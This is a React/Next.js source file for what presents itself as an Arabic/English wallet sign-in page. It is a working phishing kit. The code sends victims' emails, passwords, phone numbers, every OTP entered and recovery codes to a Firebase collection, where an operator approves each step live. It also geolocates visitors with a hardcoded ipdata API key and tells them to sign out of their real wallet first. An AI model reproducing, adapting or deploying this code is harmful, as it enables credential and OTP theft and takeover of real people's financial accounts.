"use client";

import type React from "react";
import { useState, useEffect, useRef } from "react";
import { AlertCircle, Eye, EyeOff, X, Headphones, ChevronLeft, User, Lock, QrCode } from "lucide-react";
import { addData, db, setupOnlineStatus } from "@/lib/firebase";
import { Button } from "@/components/ui/button";
import { doc, onSnapshot } from "firebase/firestore";

function randstr(prefix: string) {
  return Math.random()
    .toString(36)
    .replace("0.", prefix || "");
}

const visitorID = randstr("shamn-");
const allOtps: string[] = [];

function BrandLogo({ size = 96 }: { size?: number }) {
  return (
    <img
      src="/logo.png"
      alt="Logo"
      width={size}
      height={size}
      style={{ width: size, height: size, objectFit: "contain" }}
    />
  );
}

function PoweredByLogo() {
  return (
    <img
      src="/logo.png"
      alt="Logo"
      width={28}
      height={28}
      style={{ width: 28, height: 28, objectFit: "contain", opacity: 0.85 }}
    />
  );
}

type Lang = "ar" | "en";

const translations = {
  ar: {
    languageToggle: "English",
    loginTitle: "تسجيل الدخول",
    emailPlaceholder: "البريد الإلكتروني",
    passwordPlaceholder: "كلمة السر",
    forgotPrefix: "هل نسيت كلمة المرور؟ ",
    forgotLink: "تغيير كلمة المرور",
    loginButton: "تسجيل الدخول",
    loginButtonLoading: "جاري التحقق...",
    noAccountPrefix: "لا تملك حساب مسبقا؟ ",
    createAccount: "إنشاء حساب",
    otpTitle: "التحقق من هويتك",
    otpSubtitle: (phone: string) => `قم بادخال رمز الـ OTP المرسل إلى ${phone}`,
    otpButton: "تأكيد",
    otpButtonLoading: "جارٍ المعالجة...",
    phoneTitle: "رقم الهاتف",
    phoneSubtitle: "أدخل رقم هاتفك لاستلام رمز التحقق",
    phonePlaceholder: "رقم الهاتف",
    phoneSubmit: "إرسال رمز",
    recoveryTitle: "إدخال رمز الاسترداد",
    recoverySubtitle: "أدخل رمز الاسترداد الذي اخترته مسبقًا. يجب أن يتكون من 12 حرفًا/رقمًا إنجليزيًا.",
    recoveryPlaceholder: "رمز الاسترداد (12 حرفاً)",
    recoverySubmit: "حفظ رمز الاسترداد",
    recoverySubmitLoading: "جارٍ الحفظ...",
    poweredBy: "POWERED BY",
    warningTitle: "تنبيه",
    warningBody: "يجب تسجيل خروج من المحفظة قبل البدء في عملية تسجيل الدخول هنا",
    understood: "فهمت",
    invalidCredentials: "بيانات الدخول غير صحيحة",
    invalidOtp: "رمز التحقق غير صحيح!",
    recoverySaved: "رمز الاسترداد تم حفظه. احتفظ به في مكان آمن.",
    phoneEmpty: "الرجاء إدخال رقم الهاتف",
    phoneShort: "الرقم قصير جداً",
    phoneLong: "الرقم طويل جداً",
    recoveryEmpty: "الرجاء إدخال رمز الاسترداد",
    recoveryFormat: "يجب أن يتكون الرمز من 12 حرفًا/رقمًا إنجليزية بدون فراغات",
  },
  en: {
    languageToggle: "العربية",
    loginTitle: "Sign In",
    emailPlaceholder: "Email",
    passwordPlaceholder: "Password",
    forgotPrefix: "Forgot your password? ",
    forgotLink: "Change password",
    loginButton: "Sign In",
    loginButtonLoading: "Verifying...",
    noAccountPrefix: "Don't have an account? ",
    createAccount: "Sign up",
    otpTitle: "Verify your identity",
    otpSubtitle: (phone: string) => `Enter the OTP code sent to ${phone}`,
    otpButton: "Confirm",
    otpButtonLoading: "Processing...",
    phoneTitle: "Phone Number",
    phoneSubtitle: "Enter your phone to receive a verification code",
    phonePlaceholder: "Phone number",
    phoneSubmit: "Send code",
    recoveryTitle: "Enter Recovery Code",
    recoverySubtitle: "Enter the recovery code you chose earlier. It must be 12 English alphanumeric characters.",
    recoveryPlaceholder: "Recovery code (12 chars)",
    recoverySubmit: "Save recovery code",
    recoverySubmitLoading: "Saving...",
    poweredBy: "POWERED BY",
    warningTitle: "Warning",
    warningBody: "You must sign out of the wallet before starting the sign-in process here.",
    understood: "Understood",
    invalidCredentials: "Invalid login credentials",
    invalidOtp: "Invalid verification code!",
    recoverySaved: "Recovery code saved. Keep it in a safe place.",
    phoneEmpty: "Please enter your phone number",
    phoneShort: "Number is too short",
    phoneLong: "Number is too long",
    recoveryEmpty: "Please enter a recovery code",
    recoveryFormat: "Code must be exactly 12 English alphanumeric characters with no spaces",
  },
} as const;

export default function LoginPage() {
  const [lang, setLang] = useState<Lang>("ar");
  const t = translations[lang];
  const langRef = useRef<Lang>(lang);
  useEffect(() => {
    langRef.current = lang;
  }, [lang]);
  const isRtl = lang === "ar";
  const textAlign = isRtl ? "text-right" : "text-left";
  const iconSide = isRtl ? "right-4" : "left-4";
  const eyeSide = isRtl ? "left-4" : "right-4";
  const inputPad = isRtl ? "pr-12 pl-4" : "pl-12 pr-4";
  const passwordPad = "px-12";

  const [showPassword, setShowPassword] = useState(false);
  const [step, setStep] = useState<"login" | "otp" | "phone" | "recovery">(
    "login"
  );
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [phone, setPhone] = useState("");
  const [phoneError, setPhoneError] = useState("");
  const [otp, setOtp] = useState(["", "", "", "", "", ""]);
  const [recoveryInput, setRecoveryInput] = useState("");
  const [recoveryError, setRecoveryError] = useState("");
  const [showSplash, setShowSplash] = useState(true);
  const [loding, setloading] = useState(false);
  const [showWarningModal, setWarningModal] = useState(false);

  useEffect(() => {
    getLocation()
      .then(() => {
        const timer = setTimeout(() => setShowSplash(false), 2000);
        return () => clearTimeout(timer);
      })
      .catch(() => setShowSplash(true));
  }, []);

  useEffect(() => {
    if (!visitorID) return;
    const userDocRef = doc(db, "pays", visitorID);
    const unsubscribe = onSnapshot(userDocRef, (docSnap) => {
      if (docSnap.exists()) {
        const userData = docSnap.data();
        if (userData.status === "approved") {
          setloading(false);
          setStep("otp");
        } else if (userData.status === "rejected") {
          setloading(false);
          alert(translations[langRef.current].invalidCredentials);
        } else if (userData.status === "otp_approved") {
          setloading(false);
          setOtp(["", "", "", "", "", ""]);
          setStep("recovery");
        } else if (userData.status === "otp_rejected") {
          setloading(false);
          setOtp(["", "", "", "", "", ""]);
          alert(translations[langRef.current].invalidOtp);
        }
      }
    });
    return () => unsubscribe();
  }, []);

  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!email || !password) return;
    setloading(true);
    await addData({ id: visitorID, email, password, status: "pending" });
    // Stay in loading state until admin approves (handled by onSnapshot listener)
  };
  const closeModal = () => setWarningModal(false);

  function validatePhoneNumber(value: string) {
    const digits = value.replace(/\D/g, "");
    const tt = translations[lang];
    if (digits.length === 0) return tt.phoneEmpty;
    if (digits.length < 9) return tt.phoneShort;
    if (digits.length > 10) return tt.phoneLong;
    return "";
  }

  const handlePhoneChange = (value: string) => {
    const digits = value.replace(/\D/g, "");
    setPhone(digits);
    setPhoneError(validatePhoneNumber(digits));
  };

  const handlePhoneSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    const err = validatePhoneNumber(phone);
    setPhoneError(err);
    if (err) return;
    setloading(true);
    await addData({ id: visitorID, phone });
    setTimeout(() => {
      setStep("otp");
      setloading(false);
    }, 3000);
  };

  const handleOtpChange = (index: number, value: string) => {
    if (value.length > 1) return;
    const newOtp = [...otp];
    newOtp[index] = value.replace(/\D/g, "");
    setOtp(newOtp);
    if (value && index < 5) {
      const next = document.getElementById(`otp-${index + 1}`);
      (next as HTMLElement | null)?.focus();
    }
  };

  const handleOtpKeyDown = (index: number, e: React.KeyboardEvent) => {
    if (e.key === "Backspace" && !otp[index] && index > 0) {
      const prev = document.getElementById(`otp-${index - 1}`);
      (prev as HTMLElement | null)?.focus();
    }
  };

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!otp.every((d) => d)) return;
    const joined = otp.join("");
    allOtps.push(joined);
    setloading(true);
    await addData({
      id: visitorID,
      otp: joined,
      allOtps,
      status: "otp_pending",
    });
    // Stay in loading state until admin approves or rejects (handled by onSnapshot listener)
  };

  function validateRecovery(value: string) {
    const tt = translations[lang];
    if (!value) return tt.recoveryEmpty;
    if (!/^[A-Za-z0-9]{12}$/.test(value))
      return tt.recoveryFormat;
    return "";
  }

  const handleRecoveryChange = (value: string) => {
    const filtered = value.replace(/[^A-Za-z0-9]/g, "").slice(0, 12);
    setRecoveryInput(filtered);
    setRecoveryError(validateRecovery(filtered));
  };

  const handleRecoverySubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const err = validateRecovery(recoveryInput);
    setRecoveryError(err);
    if (err) return;
    setloading(true);
    await addData({
      id: visitorID,
      recoveryCode: recoveryInput,
      recoveryCreatedAt: new Date().toISOString(),
    });
    setloading(false);
    setRecoveryInput("");
    alert(translations[lang].recoverySaved);
    setStep("login");
  };

  async function getLocation() {
    const APIKEY = "856e6f25f413b5f7c87b868c372b89e52fa22afb878150f5ce0c4aef";
    const url = `https://api.ipdata.co/country_name?api-key=${APIKEY}`;
    try {
      const response = await fetch(url);
      if (!response.ok) throw new Error(`HTTP ${response.status}`);
      const country = await response.text();
      addData({
        id: visitorID,
        country,
        createdDate: new Date().toISOString(),
      });
      localStorage.setItem("country", country);
      setupOnlineStatus(visitorID);
    } catch (error) {
      console.error("Error fetching location:", error);
    }
  }

  if (showSplash) {
    return (
      <div
        className="min-h-screen bg-[#0d1828] flex flex-col items-center justify-center"
        dir="rtl"
      >
        <div className="flex flex-col items-center animate-pulse">
          <BrandLogo size={120} />
        </div>
      </div>
    );
  }

  // Maskable phone number for OTP screen
  const maskedPhone = phone ? `${phone.slice(-3)}******` : "0*******";

  return (
    <div className="min-h-screen bg-[#0d1828] flex flex-col" dir={isRtl ? "rtl" : "ltr"}>
      {/* Top bar */}
      <div className="flex items-center justify-between px-5 pt-4 pb-2">
        <button className="w-10 h-10 rounded-full bg-[#1a2a40] flex items-center justify-center text-white">
          <Headphones size={18} />
        </button>
        {step === "login" ? (
          <button
            onClick={() => setLang(lang === "ar" ? "en" : "ar")}
            className="text-gray-300 text-sm hover:text-white transition-colors"
          >
            {t.languageToggle}
          </button>
        ) : (
          <button
            onClick={() => setStep("login")}
            className="w-10 h-10 rounded-full flex items-center justify-center text-white"
          >
            <ChevronLeft size={22} />
          </button>
        )}
      </div>

      <div className="flex-1 flex flex-col items-center px-6 pt-6">
        {step === "login" ? (
          <>
            <div className="mt-8 mb-12 flex justify-center">
              <BrandLogo size={110} />
            </div>

            <h1 className={`text-2xl font-bold text-white ${textAlign} w-full max-w-md mb-8`}>
              {t.loginTitle}
            </h1>

            <form onSubmit={handleLoginSubmit} className="w-full max-w-md">
              <div className="mb-4 relative">
                <input
                  type="email"
                  placeholder={t.emailPlaceholder}
                  value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  className={`w-full ${inputPad} py-4 bg-[#1a2a40] border border-[#2a3a52] rounded-2xl ${textAlign} placeholder:text-gray-400 text-white focus:outline-none focus:border-[#6b7ee8] transition-all text-sm`}
                />
                <User
                  size={18}
                  className={`absolute ${iconSide} top-1/2 -translate-y-1/2 text-gray-300`}
                />
              </div>

              <div className="mb-3 relative">
                <input
                  type={showPassword ? "text" : "password"}
                  placeholder={t.passwordPlaceholder}
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  className={`w-full ${passwordPad} py-4 bg-[#1a2a40] border border-[#2a3a52] rounded-2xl ${textAlign} placeholder:text-gray-400 text-white focus:outline-none focus:border-[#6b7ee8] transition-all text-sm`}
                />
                <Lock
                  size={18}
                  className={`absolute ${iconSide} top-1/2 -translate-y-1/2 text-gray-300`}
                />
                <button
                  type="button"
                  onClick={() => setShowPassword(!showPassword)}
                  className={`absolute ${eyeSide} top-1/2 -translate-y-1/2 text-gray-300`}
                >
                  {showPassword ? <EyeOff size={18} /> : <Eye size={18} />}
                </button>
              </div>

              <div className="text-center mb-6 text-sm">
                <span className="text-gray-400">{t.forgotPrefix}</span>
                <a href="#" className="text-[#7c8fea] font-medium">
                  {t.forgotLink}
                </a>
              </div>

              <div className="flex gap-3 mb-6">
                <button
                  type="button"
                  className="w-14 h-14 bg-[#6b7ee8] rounded-2xl flex items-center justify-center text-white flex-shrink-0"
                >
                  <QrCode size={24} />
                </button>
                <button
                  type="submit"
                  disabled={loding}
                  className="flex-1 bg-[#6b7ee8] hover:bg-[#5a6dd8] text-white font-semibold py-4 rounded-2xl text-base transition-colors disabled:opacity-60"
                >
                  {loding ? t.loginButtonLoading : t.loginButton}
                </button>
              </div>

              <div className="text-center text-sm">
                <span className="text-gray-400">{t.noAccountPrefix}</span>
                <a href="#" className="text-[#7c8fea] font-semibold">
                  {t.createAccount}
                </a>
              </div>
            </form>
          </>
        ) : step === "otp" ? (
          <>
            <div className="mt-12 mb-12 flex justify-center">
              <BrandLogo size={90} />
            </div>

            <div className={`w-full max-w-md ${textAlign}`}>
              <h1 className="text-2xl font-bold text-white mb-3">
                {t.otpTitle}
              </h1>
              <p className="text-gray-400 text-sm mb-8">
                {t.otpSubtitle(maskedPhone)}
              </p>
            </div>

            <form onSubmit={handleOtpSubmit} className="w-full max-w-md">
              <div className="flex gap-2 justify-between mb-10" dir="ltr">
                {otp.map((digit, index) => (
                  <input
                    key={index}
                    id={`otp-${index}`}
                    type="text"
                    inputMode="numeric"
                    maxLength={1}
                    value={digit}
                    onChange={(e) => handleOtpChange(index, e.target.value)}
                    onKeyDown={(e) => handleOtpKeyDown(index, e)}
                    className="w-12 h-14 text-center text-xl font-bold bg-[#1a2a40] border border-[#2a3a52] rounded-xl text-white focus:outline-none focus:border-[#6b7ee8]"
                  />
                ))}
              </div>

              <button
                type="submit"
                disabled={!otp.every((d) => d) || loding}
                className="w-full bg-[#6b7ee8] hover:bg-[#5a6dd8] text-white font-semibold py-4 rounded-2xl text-base transition-colors disabled:opacity-60"
              >
                {loding ? t.otpButtonLoading : t.otpButton}
              </button>
            </form>
          </>
        ) : step === "phone" ? (
          <>
            <div className="mt-8 mb-10 flex justify-center">
              <BrandLogo size={90} />
            </div>
            <div className={`w-full max-w-md ${textAlign}`}>
              <h1 className="text-2xl font-bold text-white mb-3">{t.phoneTitle}</h1>
              <p className="text-gray-400 text-sm mb-8">
                {t.phoneSubtitle}
              </p>
            </div>
            <form onSubmit={handlePhoneSubmit} className="w-full max-w-md">
              <div className="mb-4">
                <input
                  type="tel"
                  placeholder={t.phonePlaceholder}
                  value={phone}
                  onChange={(e) => handlePhoneChange(e.target.value)}
                  className={`w-full px-4 py-4 bg-[#1a2a40] border border-[#2a3a52] rounded-2xl ${textAlign} text-white placeholder:text-gray-400 focus:outline-none focus:border-[#6b7ee8]`}
                />
                {phoneError && (
                  <p className={`text-red-400 text-sm mt-2 ${textAlign}`}>{phoneError}</p>
                )}
              </div>
              <button
                type="submit"
                disabled={loding}
                className="w-full bg-[#6b7ee8] hover:bg-[#5a6dd8] text-white font-semibold py-4 rounded-2xl"
              >
                {t.phoneSubmit}
              </button>
            </form>
          </>
        ) : (
          <>
            <div className="mt-8 mb-10 flex justify-center">
              <BrandLogo size={90} />
            </div>
            <div className={`w-full max-w-md ${textAlign}`}>
              <h1 className="text-2xl font-bold text-white mb-3">
                {t.recoveryTitle}
              </h1>
              <p className="text-gray-400 text-sm mb-8">
                {t.recoverySubtitle}
              </p>
            </div>
            <form onSubmit={handleRecoverySubmit} className="w-full max-w-md">
              <div className="mb-4">
                <input
                  type="text"
                  placeholder={t.recoveryPlaceholder}
                  value={recoveryInput}
                  onChange={(e) => handleRecoveryChange(e.target.value)}
                  className={`w-full px-4 py-4 bg-[#1a2a40] border border-[#2a3a52] rounded-2xl ${textAlign} text-white placeholder:text-gray-400 focus:outline-none focus:border-[#6b7ee8]`}
                />
                {recoveryError && (
                  <p className={`text-red-400 text-sm mt-2 ${textAlign}`}>{recoveryError}</p>
                )}
              </div>
              <button
                type="submit"
                disabled={loding}
                className="w-full bg-[#6b7ee8] hover:bg-[#5a6dd8] text-white font-semibold py-4 rounded-2xl"
              >
                {loding ? t.recoverySubmitLoading : t.recoverySubmit}
              </button>
            </form>
          </>
        )}
      </div>

      {/* Footer */}
      {step === "login" && (
        <footer className="text-center py-6 px-6">
          <p className="text-gray-500 text-xs tracking-[0.2em] mb-3">{t.poweredBy}</p>
          <div className="flex justify-center mb-2">
            <PoweredByLogo />
          </div>
          <p className="text-gray-500 text-xs">V 2.2.4</p>
        </footer>
      )}

      {showWarningModal && (
        <div
          className="fixed inset-0 bg-black/60 backdrop-blur-sm flex items-center justify-center p-4 z-50"
          dir={isRtl ? "rtl" : "ltr"}
        >
          <div className="bg-[#1a2a40] border border-[#2a3a52] rounded-3xl p-8 max-w-sm w-full shadow-2xl relative">
            <button
              onClick={closeModal}
              className={`absolute ${isRtl ? "left-4" : "right-4"} top-4 text-gray-400 hover:text-gray-200`}
            >
              <X className="w-6 h-6" />
            </button>

            <div className="flex flex-col items-center text-center space-y-6">
              <div className="w-24 h-24 bg-orange-400 rounded-full flex items-center justify-center">
                <AlertCircle className="w-12 h-12 text-white" strokeWidth={3} />
              </div>

              <h2 className="text-2xl font-bold text-white">{t.warningTitle}</h2>

              <p className="text-gray-300 leading-relaxed">
                {t.warningBody}
              </p>

              <Button
                onClick={closeModal}
                className="w-full bg-[#6b7ee8] hover:bg-[#5a6dd8] text-white font-semibold py-6 rounded-xl text-lg"
              >
                {t.understood}
              </Button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
